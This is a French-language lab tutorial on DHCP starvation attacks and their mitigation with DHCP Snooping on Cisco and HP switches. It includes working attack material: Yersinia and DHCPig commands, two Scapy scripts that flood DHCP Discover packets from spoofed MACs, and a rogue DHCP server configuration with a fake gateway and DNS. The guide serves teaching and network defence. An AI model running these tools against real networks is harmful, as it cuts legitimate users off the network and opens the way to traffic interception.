# 🛡️ Guide DHCP Starvation & DHCP Snooping

> **⚠️ AVERTISSEMENT DE SÉCURITÉ**  
> Ce guide est destiné exclusivement à des fins éducatives dans un environnement de laboratoire contrôlé. L'exécution de ces attaques sur des réseaux sans autorisation explicite est illégale et peut entraîner des poursuites judiciaires.

---

## 📋 Table des matières

1. [Introduction au protocole DHCP](#1-introduction-au-protocole-dhcp)
2. [L'attaque DHCP Starvation](#2-lattaque-dhcp-starvation)
3. [Tutoriel pratique de l'attaque](#3-tutoriel-pratique-de-lattaque)
4. [La contre-mesure : DHCP Snooping](#4-la-contre-mesure-dhcp-snooping)
5. [Configuration pratique DHCP Snooping](#5-configuration-pratique-dhcp-snooping)
6. [Laboratoire complet](#6-laboratoire-complet)
7. [Questions d'évaluation](#7-questions-dévaluation)

---

## 1. Introduction au protocole DHCP

### 1.1 Qu'est-ce que DHCP ?

**DHCP (Dynamic Host Configuration Protocol)** est un protocole réseau client-serveur qui automatise l'attribution des configurations IP aux équipements d'un réseau.

**Port utilisé :** 
- Serveur : UDP 67
- Client : UDP 68

### 1.2 Le processus DHCP - DORA

```
┌─────────┐                                    ┌─────────────┐
│ Client  │                                    │   Serveur   │
│         │                                    │    DHCP     │
└────┬────┘                                    └──────┬──────┘
     │                                                │
     │  1. DHCP DISCOVER (Broadcast)                 │
     │  "Y a-t-il un serveur DHCP ?"                │
     │───────────────────────────────────────────────>│
     │                                                │
     │  2. DHCP OFFER (Unicast)                      │
     │  "Voici 192.168.1.100 disponible"            │
     │<───────────────────────────────────────────────│
     │                                                │
     │  3. DHCP REQUEST (Broadcast)                  │
     │  "J'accepte 192.168.1.100"                   │
     │───────────────────────────────────────────────>│
     │                                                │
     │  4. DHCP ACK (Unicast)                        │
     │  "Confirmé ! Voici ta config complète"       │
     │<───────────────────────────────────────────────│
     │                                                │
```

### 1.3 Informations fournies par DHCP

| Paramètre | Exemple | Description |
|-----------|---------|-------------|
| **Adresse IP** | 192.168.1.100 | Adresse unique du client |
| **Masque de sous-réseau** | 255.255.255.0 | Définit le réseau local |
| **Passerelle par défaut** | 192.168.1.1 | Routeur vers Internet |
| **Serveurs DNS** | 8.8.8.8, 8.8.4.4 | Résolution de noms de domaine |
| **Durée de bail** | 86400 sec (24h) | Temps de validité de l'IP |

### 1.4 Configuration d'un serveur DHCP (exemple Linux)

```bash
# Installation du serveur DHCP sur Debian/Ubuntu
sudo apt update
sudo apt install isc-dhcp-server -y

# Configuration du fichier /etc/dhcp/dhcpd.conf
sudo nano /etc/dhcp/dhcpd.conf
```

**Contenu du fichier de configuration :**

```conf
# Configuration globale
default-lease-time 600;
max-lease-time 7200;
authoritative;

# Définition du sous-réseau
subnet 192.168.1.0 netmask 255.255.255.0 {
  range 192.168.1.100 192.168.1.150;  # Pool de 51 adresses
  option routers 192.168.1.1;
  option subnet-mask 255.255.255.0;
  option domain-name-servers 8.8.8.8, 8.8.4.4;
  option domain-name "lab.local";
}
```

```bash
# Démarrer le service
sudo systemctl start isc-dhcp-server
sudo systemctl enable isc-dhcp-server

# Vérifier le statut
sudo systemctl status isc-dhcp-server

# Voir les baux actifs
sudo cat /var/lib/dhcp/dhcpd.leases
```

---

## 2. L'attaque DHCP Starvation

### 2.1 Principe de l'attaque

**DHCP Starvation** est une attaque de **déni de service (DoS)** qui consiste à épuiser le pool d'adresses IP disponibles d'un serveur DHCP.

```
┌──────────────┐                          ┌──────────────┐
│  Attaquant   │                          │   Serveur    │
│  (Kali/BT)   │                          │     DHCP     │
└──────┬───────┘                          └──────┬───────┘
       │                                         │
       │  DISCOVER (MAC: AA:AA:AA:00:00:01)     │
       │─────────────────────────────────────────>│
       │                 OFFER (192.168.1.100)   │
       │<─────────────────────────────────────────│
       │                                         │
       │  DISCOVER (MAC: AA:AA:AA:00:00:02)     │
       │─────────────────────────────────────────>│
       │                 OFFER (192.168.1.101)   │
       │<─────────────────────────────────────────│
       │                                         │
       │  DISCOVER (MAC: AA:AA:AA:00:00:03)     │
       │─────────────────────────────────────────>│
       │                ... x 1000 ...           │
       │                                         │
       │         💀 POOL DHCP ÉPUISÉ 💀          │
       │                                         │
```

### 2.2 Déroulement de l'attaque

1. **L'attaquant génère massivement des requêtes DHCP Discover**
2. **Chaque requête utilise une adresse MAC différente** (spoofing MAC)
3. Le serveur DHCP répond avec des DHCP Offer
4. L'attaquant peut envoyer des DHCP Request pour confirmer les IP
5. **Le pool d'adresses est complètement épuisé**
6. ❌ Les clients légitimes ne peuvent plus obtenir d'adresse IP

### 2.3 Impact de l'attaque

| Impact | Conséquence |
|--------|-------------|
| 🚫 **Déni de service** | Nouveaux utilisateurs ne peuvent pas se connecter |
| 📵 **Perte de connectivité** | Clients existants perdent leur IP après expiration du bail |
| 🔓 **Porte d'entrée** | Permet des attaques secondaires (Rogue DHCP, MITM) |
| 💰 **Coût opérationnel** | Intervention technique urgente nécessaire |
| ⚖️ **Non-conformité** | Violation des SLA et politiques de sécurité |

---

## 3. Tutoriel pratique de l'attaque

### 3.1 Environnement de laboratoire requis

#### Architecture réseau recommandée

```
┌─────────────────────────────────────────────────────┐
│                   Réseau Isolé                      │
│                  192.168.1.0/24                     │
└─────────────────────────────────────────────────────┘
              │                │               │
              │                │               │
      ┌───────▼──────┐  ┌──────▼─────┐  ┌─────▼──────┐
      │   Machine    │  │   Switch   │  │   Client   │
      │  Attaquant   │  │  (optionel)│  │  Légitime  │
      │  Kali Linux  │  │            │  │  (Victime) │
      └──────────────┘  └────────────┘  └────────────┘
              │                              │
              └──────────────┬───────────────┘
                             │
                      ┌──────▼─────┐
                      │  Serveur   │
                      │    DHCP    │
                      └────────────┘
```

#### Matériel/Logiciel nécessaire

- **Machine attaquant** : Kali Linux / Parrot OS / BackBox
- **Serveur DHCP** : Ubuntu Server / Windows Server / Routeur
- **Client victime** : N'importe quel OS
- **Switch** (optionnel) : Pour tests avec DHCP Snooping
- **Virtualisation** : VirtualBox, VMware, GNS3, EVE-NG

### 3.2 Préparation de l'environnement

#### Étape 1 : Configuration du serveur DHCP

```bash
# Sur Ubuntu Server
sudo apt update
sudo apt install isc-dhcp-server -y

# Configurer l'interface réseau
sudo nano /etc/default/isc-dhcp-server
```

Ajouter :
```
INTERFACESv4="eth0"
```

```bash
# Configuration du pool DHCP
sudo nano /etc/dhcp/dhcpd.conf
```

```conf
subnet 192.168.1.0 netmask 255.255.255.0 {
  range 192.168.1.100 192.168.1.120;  # Petit pool de 21 IPs pour le test
  option routers 192.168.1.1;
  option subnet-mask 255.255.255.0;
  option domain-name-servers 8.8.8.8;
  default-lease-time 600;
  max-lease-time 7200;
}
```

```bash
# Démarrer le service
sudo systemctl restart isc-dhcp-server
sudo systemctl status isc-dhcp-server
```

#### Étape 2 : Vérifier le fonctionnement normal

```bash
# Sur le client légitime
sudo dhclient -r  # Libérer l'IP actuelle
sudo dhclient -v  # Demander une nouvelle IP
ip addr show      # Vérifier l'IP obtenue
```

### 3.3 Méthode 1 : Attaque avec Yersinia

#### Installation de Yersinia

```bash
# Sur Kali Linux (déjà préinstallé généralement)
sudo apt update
sudo apt install yersinia -y

# Vérifier l'installation
yersinia -V
```

#### Lancement de l'attaque - Interface graphique

```bash
# Démarrer l'interface graphique
sudo yersinia -G
```

**Étapes dans l'interface :**

1. Cliquez sur **"Launch Attack"**
2. Sélectionnez **"DHCP"** dans le menu
3. Choisissez **"Sending DISCOVER packet"** 
4. Cliquez sur **"OK"**

![Yersinia GUI](https://i.imgur.com/example.png)

#### Lancement de l'attaque - Ligne de commande

```bash
# Mode interactif
sudo yersinia -I

# Dans l'interface :
# 1. Appuyez sur 'h' pour l'aide
# 2. Appuyez sur 'g' pour sélectionner DHCP
# 3. Appuyez sur 'x' pour lister les attaques
# 4. Appuyez sur '1' pour DHCP Discover Attack
# 5. Appuyez sur 'q' pour quitter
```

**Mode automatique (recommandé) :**

```bash
# Attaque DHCP Starvation automatique
sudo yersinia dhcp -attack 1 -interface eth0

# Options utiles :
# -attack 1 : DHCP Discover Attack
# -interface eth0 : Interface réseau à utiliser
```

#### Monitoring pendant l'attaque

```bash
# Terminal 1 : Lancer l'attaque
sudo yersinia dhcp -attack 1 -interface eth0

# Terminal 2 : Observer le pool DHCP sur le serveur
watch -n 1 'sudo cat /var/lib/dhcp/dhcpd.leases | grep "lease" | wc -l'

# Terminal 3 : Capturer le trafic
sudo tcpdump -i eth0 -n port 67 or port 68
```

### 3.4 Méthode 2 : Attaque avec Scapy

#### Script Python avec Scapy

```python
#!/usr/bin/env python3
"""
DHCP Starvation Attack Script
AVERTISSEMENT : À utiliser uniquement dans un environnement de test
"""

from scapy.all import *
import random
import time

def generate_random_mac():
    """Génère une adresse MAC aléatoire"""
    return "02:00:00:%02x:%02x:%02x" % (
        random.randint(0, 255),
        random.randint(0, 255),
        random.randint(0, 255)
    )

def dhcp_starvation(interface, count=100):
    """
    Effectue une attaque DHCP Starvation
    
    Args:
        interface: Interface réseau à utiliser (ex: 'eth0')
        count: Nombre de requêtes DHCP à envoyer
    """
    print(f"[*] Démarrage de l'attaque DHCP Starvation sur {interface}")
    print(f"[*] Nombre de requêtes: {count}")
    
    for i in range(count):
        # Générer une MAC aléatoire
        fake_mac = generate_random_mac()
        
        # Créer le paquet DHCP Discover
        dhcp_discover = (
            Ether(dst="ff:ff:ff:ff:ff:ff", src=fake_mac) /
            IP(src="0.0.0.0", dst="255.255.255.255") /
            UDP(sport=68, dport=67) /
            BOOTP(chaddr=mac2str(fake_mac)) /
            DHCP(options=[("message-type", "discover"), "end"])
        )
        
        # Envoyer le paquet
        sendp(dhcp_discover, iface=interface, verbose=0)
        
        if (i + 1) % 10 == 0:
            print(f"[+] {i + 1} requêtes DHCP envoyées avec MAC {fake_mac}")
        
        # Petit délai pour ne pas saturer le réseau
        time.sleep(0.01)
    
    print(f"[✓] Attaque terminée : {count} requêtes envoyées")

if __name__ == "__main__":
    # Configuration
    INTERFACE = "eth0"  # Modifier selon votre interface
    REQUEST_COUNT = 100  # Nombre de requêtes à envoyer
    
    print("""
    ╔═══════════════════════════════════════════════╗
    ║     DHCP Starvation Attack Script             ║
    ║     ⚠️  USAGE ÉDUCATIF UNIQUEMENT ⚠️          ║
    ╚═══════════════════════════════════════════════╝
    """)
    
    try:
        dhcp_starvation(INTERFACE, REQUEST_COUNT)
    except KeyboardInterrupt:
        print("\n[!] Attaque interrompue par l'utilisateur")
    except Exception as e:
        print(f"[!] Erreur : {e}")
```

#### Utilisation du script

```bash
# Sauvegarder le script
nano dhcp_starvation.py

# Coller le code ci-dessus

# Rendre exécutable
chmod +x dhcp_starvation.py

# Installer Scapy si nécessaire
sudo apt install python3-scapy -y

# Exécuter l'attaque
sudo python3 dhcp_starvation.py
```

### 3.5 Méthode 3 : Attaque avec DHCPig

#### Installation de DHCPig

```bash
# Cloner le dépôt
git clone https://github.com/kamorin/DHCPig.git
cd DHCPig

# Installer les dépendances
sudo apt install python3-scapy -y

# Vérifier
python3 pig.py --help
```

#### Utilisation de DHCPig

```bash
# Attaque basique
sudo python3 pig.py eth0

# Avec options avancées
sudo python3 pig.py eth0 -m 100 -v

# Options :
# -m : Nombre de MACs à usurper
# -v : Mode verbeux
# -f : Mode rapide (fast)
```

### 3.6 Vérification du succès de l'attaque

#### Sur le serveur DHCP

```bash
# Afficher tous les baux actifs
sudo cat /var/lib/dhcp/dhcpd.leases

# Compter le nombre de baux
sudo grep "lease" /var/lib/dhcp/dhcpd.leases | wc -l

# Voir les logs en temps réel
sudo tail -f /var/log/syslog | grep dhcp
```

#### Sur un client légitime

```bash
# Tenter d'obtenir une IP
sudo dhclient -v eth0

# Message attendu si l'attaque réussit :
# "DHCPDISCOVER on eth0 to 255.255.255.255 port 67 interval X"
# "No DHCPOFFERS received."
# "No working leases in persistent database - sleeping."
```

#### Avec Wireshark

```bash
# Lancer Wireshark
sudo wireshark &

# Filtre de capture
udp port 67 or udp port 68

# Observations :
# - Nombreux paquets DHCP Discover avec MACs différentes
# - DHCP Offer du serveur
# - Absence d'offres pour les clients légitimes
```

---

## 4. La contre-mesure : DHCP Snooping

### 4.1 Qu'est-ce que DHCP Snooping ?

**DHCP Snooping** est une fonctionnalité de sécurité des switches qui agit comme un **pare-feu DHCP de couche 2**.

### 4.2 Fonctionnement

```
                    ┌─────────────────┐
                    │  Serveur DHCP   │
                    │  192.168.1.10   │
                    └────────┬────────┘
                             │
                    ┌────────▼────────┐
                    │   Port TRUSTED  │ ✓ Tous les messages autorisés
                    │                 │
                    │     SWITCH      │
                    │ DHCP Snooping   │
                    │    ACTIVÉ       │
                    │                 │
          ┌─────────┴─────────┬───────────────┐
          │ UNTRUSTED         │ UNTRUSTED     │
          ▼                   ▼               ▼
    ┌──────────┐        ┌──────────┐   ┌──────────┐
    │ Client 1 │        │ Client 2 │   │Attaquant │
    └──────────┘        └──────────┘   └──────────┘
    ✓ Discover/Request  ✓ Discover/Req ❌ Offer/ACK bloqués
```

### 4.3 Ports Trusted vs Untrusted

| Type | Connexion | Messages autorisés |
|------|-----------|-------------------|
| **Trusted** | Serveurs DHCP, Uplink switches | Tous les messages DHCP |
| **Untrusted** | Clients finaux | Discover, Request, Release, Decline uniquement |

### 4.4 DHCP Binding Table

La **table de liaison** (binding table) enregistre :

| MAC Address | IP Address | Lease | Type | VLAN | Interface |
|-------------|------------|-------|------|------|-----------|
| 00:1A:2B:3C:4D:5E | 192.168.1.100 | 600 | dhcp-snooping | 10 | Fa0/1 |
| 00:1A:2B:3C:4D:5F | 192.168.1.101 | 600 | dhcp-snooping | 10 | Fa0/2 |

### 4.5 Protection contre DHCP Starvation

```
┌──────────────┐                          ┌──────────────┐
│  Attaquant   │                          │    Switch    │
└──────┬───────┘                          │DHCP Snooping │
       │                                  └──────┬───────┘
       │                                         │
       │  DISCOVER (MAC: AA:00:00:00:01)        │
       │─────────────────────────────────────────>│
       │                                         │ ✓ Autorisé (Discover)
       │                                         │
       │  DISCOVER (MAC: AA:00:00:00:02)        │
       │─────────────────────────────────────────>│
       │                                         │ ✓ Vérifie rate limiting
       │                                         │
       │  ... (100 requêtes/seconde) ...        │
       │─────────────────────────────────────────>│
       │                                         │ ❌ BLOQUÉ !
       │                                         │ (Rate limiting dépassé)
       │                                         │
       │  OFFER (Rogue DHCP)                    │
       │─────────────────────────────────────────>│
       │                                         │ ❌ BLOQUÉ !
       │                                         │ (Port untrusted)
       │                                         │
```

---

## 5. Configuration pratique DHCP Snooping

### 5.1 Configuration sur switch Cisco

#### Configuration de base

```cisco
! Entrer en mode configuration
Switch> enable
Switch# configure terminal

! Activer DHCP Snooping globalement
Switch(config)# ip dhcp snooping

! Activer DHCP Snooping sur les VLANs spécifiques
Switch(config)# ip dhcp snooping vlan 10,20,30

! Configurer le port connecté au serveur DHCP comme trusted
Switch(config)# interface GigabitEthernet0/1
Switch(config-if)# description "Lien vers serveur DHCP"
Switch(config-if)# ip dhcp snooping trust
Switch(config-if)# exit

! Par défaut, tous les autres ports sont untrusted
! Configurer rate limiting sur les ports clients
Switch(config)# interface range FastEthernet0/1-24
Switch(config-if-range)# description "Ports clients"
Switch(config-if-range)# ip dhcp snooping limit rate 10
Switch(config-if-range)# exit

! Activer la vérification de l'adresse MAC source
Switch(config)# ip dhcp snooping verify mac-address

! Sauvegarder la configuration
Switch(config)# end
Switch# write memory
```

#### Configuration avancée

```cisco
! Configuration Option 82 (insertion d'informations)
Switch(config)# ip dhcp snooping information option

! Désactiver Option 82 si le serveur DHCP ne le supporte pas
Switch(config)# no ip dhcp snooping information option

! Configurer la base de données de liaison (binding database)
Switch(config)# ip dhcp snooping database flash:dhcp-snooping-db

! Ou sur un serveur TFTP
Switch(config)# ip dhcp snooping database tftp://192.168.1.50/dhcp-db

! Timeout pour écriture dans la DB
Switch(config)# ip dhcp snooping database write-delay 300

! Configuration par interface spécifique
Switch(config)# interface FastEthernet0/5
Switch(config-if)# description "Port pour administrateur"
Switch(config-if)# ip dhcp snooping trust
Switch(config-if)# exit
```

### 5.2 Vérification et monitoring

```cisco
! Vérifier la configuration globale
Switch# show ip dhcp snooping

! Afficher la binding table
Switch# show ip dhcp snooping binding

! Statistiques par interface
Switch# show ip dhcp snooping statistics

! Exemple de sortie de 'show ip dhcp snooping binding' :
! MacAddress         IpAddress    Lease(sec)  Type       VLAN  Interface
! ------------------  -----------  ----------  ---------  ----  --------------------
! 00:1A:2B:3C:4D:5E  192.168.1.100  600      dhcp-snoop  10    FastEthernet0/1
! 00:1A:2B:3C:4D:5F  192.168.1.101  600      dhcp-snoop  10    FastEthernet0/2

! Voir les violations
Switch# show ip dhcp snooping statistics
```

### 5.3 Configuration sur switch HP/Aruba

```
! Mode configuration
HP-Switch> enable
HP-Switch# configure terminal

! Activer DHCP Snooping
HP-Switch(config)# dhcp-snooping

! Configurer les VLANs
HP-Switch(config)# dhcp-snooping vlan 10

! Port trusted
HP-Switch(config)# interface 1
HP-Switch(config-if)# dhcp-snooping trust
HP-Switch(config-if)# exit

! Port untrusted avec rate limit
HP-Switch(config)# interface 2-24
HP-Switch(config-if)# no dhcp-snooping trust
HP-Switch(config-if)# exit

! Sauvegarder
HP-Switch(config)# write memory
```

### 5.4 Dépannage

#### Problèmes courants

**1. Les clients légitimes ne reçoivent pas d'IP**

```cisco
! Vérifier que le port du serveur DHCP est trusted
Switch# show ip dhcp snooping

! Si non, configurer :
Switch(config)# interface GigabitEthernet0/1
Switch(config-if)# ip dhcp snooping trust
```

**2. Messages "DHCP_SNOOPING_UNTRUSTED_PORT"**

```cisco
! Vérifier les logs
Switch# show logging | include DHCP

! Exemple de log :
! %DHCP_SNOOPING-4-DHCP_SNOOPING_UNTRUSTED_PORT: DHCP packet received on 
! untrusted port FastEthernet0/2

! Solution : Configurer le port comme trusted si nécessaire
```

**3. Option 82 provoque des rejets**

```cisco
! Désactiver Option 82
Switch(config)# no ip dhcp snooping information option
```

---

## 6. Laboratoire complet

### 6.1 Topologie du laboratoire

```
                    Internet
                       │
                       │
                ┌──────▼──────┐
                │   Routeur   │
                │192.168.1.1  │
                └──────┬──────┘
                       │
         ┌─────────────┴─────────────┐
         │                           │
   ┌─────▼──────┐            ┌──────▼──────┐
   │  Serveur   │            │   Switch    │
   │   DHCP     │            │   Cisco     │
   │ .1.10/24   │            │ 3560/2960   │
   └─────┬──────┘            └──────┬──────┘
         │                          │
         │         ┌────────────────┴────────────────┐
         │         │                │                │
         │    ┌────▼─────┐    ┌─────▼────┐    ┌─────▼─────┐
         │    │ Client 1 │    │ Client 2 │    │ Attaquant │
         │    │  Victim  │    │  Victim  │    │Kali Linux │
         │    └──────────┘    └──────────┘    └───────────┘
         │
         └─── GigabitEthernet0/1 (Trusted)
              FastEthernet0/1-3 (Untrusted)
```

### 6.2 Scénarios de test

#### Scénario 1 : Attaque DHCP Starvation sans protection

**Objectif :** Démontrer l'impact de l'attaque

**Étapes :**

1. Configurer le serveur DHCP avec un petit pool (20 IPs)
2. Connecter 2 clients légitimes et vérifier qu'ils obtiennent une IP
3. Lancer l'attaque depuis Kali avec Yersinia
4. Observer l'épuisement du pool DHCP
5. Tenter de connecter un nouveau client → ❌ Échec

**Commandes :**

```bash
# Sur Kali (Attaquant)
sudo yersinia dhcp -attack 1 -interface eth0

# Sur Serveur DHCP
watch -n 2 'sudo grep "lease" /var/lib/dhcp/dhcpd.leases | wc -l'

# Sur Client 3 (nouveau)
sudo dhclient -v eth0
# Résultat attendu : Aucune IP obtenue
```

#### Scénario 2 : Protection avec DHCP Snooping

**Objectif :** Montrer l'efficacité de DHCP Snooping

**Étapes :**

1. Configurer DHCP Snooping sur le switch
2. Définir le port vers le serveur DHCP comme trusted
3. Configurer un rate limit de 10 paquets/sec sur les ports clients
4. Relancer l'attaque
5. Observer le blocage des requêtes excessives

**Commandes :**

```cisco
! Sur le Switch
Switch# configure terminal
Switch(config)# ip dhcp snooping
Switch(config)# ip dhcp snooping vlan 1
Switch(config)# interface GigabitEthernet0/1
Switch(config-if)# ip dhcp snooping trust
Switch(config-if)# exit
Switch(config)# interface range FastEthernet0/1-24
Switch(config-if-range)# ip dhcp snooping limit rate 10
Switch(config-if-range)# exit
Switch(config)# end

! Vérifier
Switch# show ip dhcp snooping
```

```bash
# Sur Kali (Attaquant)
sudo yersinia dhcp -attack 1 -interface eth0
# Résultat attendu : Port bloqué après dépassement du rate limit

# Sur le Switch, vérifier les violations
Switch# show ip dhcp snooping statistics
```

#### Scénario 3 : Attaque Rogue DHCP

**Objectif :** Tester le blocage de serveurs DHCP malveillants

**Étapes :**

1. Activer DHCP Snooping
2. Installer un serveur DHCP sur la machine attaquante
3. Tenter de répondre aux requêtes DHCP des clients
4. Observer le blocage des messages DHCP Offer/ACK depuis le port untrusted

**Commandes :**

```bash
# Sur Kali (Rogue DHCP Server)
sudo apt install isc-dhcp-server -y
sudo nano /etc/dhcp/dhcpd.conf

# Configuration malveillante
subnet 192.168.1.0 netmask 255.255.255.0 {
  range 192.168.1.200 192.168.1.250;
  option routers 192.168.1.254;  # Fausse passerelle
  option domain-name-servers 10.10.10.10;  # Faux DNS
}

sudo systemctl start isc-dhcp-server
```

```cisco
! Sur le Switch, observer les messages bloqués
Switch# show ip dhcp snooping statistics

! Logs du switch
Switch# show logging | include DHCP_SNOOPING
! Message attendu :
! %DHCP_SNOOPING-4-DHCP_SNOOPING_UNTRUSTED_PORT: DHCP_OFFER received
! on untrusted port FastEthernet0/3
```

### 6.3 Exercices pratiques

#### Exercice 1 : Épuisement contrôlé

**Mission :** Épuiser un pool DHCP de 10 adresses en moins de 30 secondes

```bash
# Créer un script personnalisé
cat > mini_dhcp_attack.py << 'EOF'
#!/usr/bin/env python3
from scapy.all import *
import sys

def attack(iface, count=10):
    for i in range(count):
        mac = f"02:00:00:00:00:{i:02x}"
        pkt = Ether(dst="ff:ff:ff:ff:ff:ff", src=mac)/IP(src="0.0.0.0", dst="255.255.255.255")/UDP(sport=68, dport=67)/BOOTP(chaddr=mac2str(mac))/DHCP(options=[("message-type","discover"),"end"])
        sendp(pkt, iface=iface, verbose=0)
        print(f"[+] Sent request {i+1} with MAC {mac}")

if __name__ == "__main__":
    attack(sys.argv[1] if len(sys.argv) > 1 else "eth0", 10)
EOF

chmod +x mini_dhcp_attack.py
sudo python3 mini_dhcp_attack.py eth0
```

**Question :** Combien de temps faut-il pour épuiser le pool ?

#### Exercice 2 : Configuration sécurisée

**Mission :** Configurer un switch avec DHCP Snooping selon les best practices

**Checklist :**
- [ ] DHCP Snooping activé sur tous les VLANs utilisateurs
- [ ] Ports serveurs DHCP configurés comme trusted
- [ ] Rate limiting de 10-15 paquets/sec sur les ports utilisateurs
- [ ] Vérification MAC activée
- [ ] Binding database sauvegardée
- [ ] Logs activés pour les violations

#### Exercice 3 : Analyse forensique

**Mission :** Analyser une capture Wireshark d'une attaque DHCP Starvation

```bash
# Capturer pendant l'attaque
sudo tcpdump -i eth0 -w dhcp_attack.pcap port 67 or port 68

# Analyser avec tshark
tshark -r dhcp_attack.pcap -Y "dhcp" -T fields -e eth.src -e dhcp.option.dhcp | sort | uniq -c | sort -rn
```

**Questions :**
1. Combien d'adresses MAC uniques sont observées ?
2. Quel est le taux de requêtes DHCP Discover par seconde ?
3. Y a-t-il des messages DHCP Offer du serveur légitime ?

---

## 7. Questions d'évaluation

### Questions théoriques

1. **Expliquez les 4 étapes du processus DHCP (DORA)**

2. **Quelle est la différence entre un port trusted et untrusted en DHCP Snooping ?**

3. **Pourquoi DHCP Starvation est-elle considérée comme une attaque DoS ?**

4. **Quels types de messages DHCP sont bloqués sur un port untrusted avec DHCP Snooping activé ?**

5. **À quoi sert la DHCP Binding Table ?**

### Questions pratiques

6. **Écrivez la commande Cisco pour :**
   - Activer DHCP Snooping sur les VLANs 10, 20 et 30
   - Configurer GigabitEthernet0/1 comme trusted
   - Limiter le taux de paquets DHCP à 15 par seconde sur FastEthernet0/5

7. **Analysez cette sortie et identifiez le problème :**
   ```
   Switch# show ip dhcp snooping binding
   
   MacAddress          IpAddress        Lease(sec)  Type           VLAN  Interface
   ------------------  ---------------  ----------  -------------  ----  --------------------
   Total number of bindings: 0
   ```

8. **Un client légitime ne peut pas obtenir d'IP après activation de DHCP Snooping. Quelles sont les 3 premières vérifications à effectuer ?**

### Cas pratique

9. **Scénario de sécurité :**

   Vous êtes administrateur réseau d'une entreprise. Lundi matin, plusieurs utilisateurs signalent qu'ils ne peuvent pas se connecter au réseau. Vous constatez :
   
   - Le serveur DHCP affiche 254 baux actifs (pool de 192.168.1.10 à 192.168.1.254)
   - Wireshark montre des centaines de requêtes DHCP avec des MACs différentes
   - Aucun DHCP Snooping n'est configuré

   **Questions :**
   - a) Quel type d'attaque est en cours ?
   - b) Quelle est la solution immédiate pour restaurer le service ?
   - c) Quelle configuration mettriez-vous en place pour prévenir ce problème ?
   - d) Rédigez les commandes Cisco nécessaires

### QCM

10. **DHCP Snooping protège contre : (plusieurs réponses possibles)**
    - [ ] A) DHCP Starvation
    - [ ] B) Rogue DHCP Server
    - [ ] C) ARP Spoofing (partiellement)
    - [ ] D) Attaques DDoS de couche 7
    - [ ] E) IP Spoofing

---

## 📚 Ressources supplémentaires

### Documentation officielle

- [RFC 2131 - DHCP Protocol](https://www.rfc-editor.org/rfc/rfc2131)
- [Cisco - Configuring DHCP Snooping](https://www.cisco.com/c/en/us/td/docs/switches/lan/catalyst3750/software/release/12-2_55_se/configuration/guide/scg3750/swdhcp82.html)
- [DHCP Snooping Best Practices](https://www.cisco.com/c/en/us/support/docs/ip/dynamic-host-configuration-protocol-dhcp/13895-dhcp-snooping.html)

### Outils

- **Yersinia** : https://github.com/tomac/yersinia
- **DHCPig** : https://github.com/kamorin/DHCPig
- **Scapy** : https://scapy.net/
- **Wireshark** : https://www.wireshark.org/

### Lectures recommandées

- "Network Security Assessment" - Chris McNab
- "CCNA Security Official Cert Guide" - Omar Santos
- "The Art of Network Penetration Testing" - Royce Davis

---

## ⚠️ Avertissement légal final

Ce guide est fourni à des fins **strictement éducatives**. 

**Vous ne devez JAMAIS :**
- Exécuter ces attaques sur des réseaux que vous ne possédez pas
- Utiliser ces techniques sans autorisation écrite explicite
- Perturber des services réseau sans consentement

**Les conséquences légales incluent :**
- Poursuites pénales
- Amendes importantes
- Peines de prison
- Interdiction d'exercer dans l'IT

**Utilisez ces connaissances de manière éthique et responsable.**

---



**Bon apprentissage et restez éthiques ! 🛡️🔒**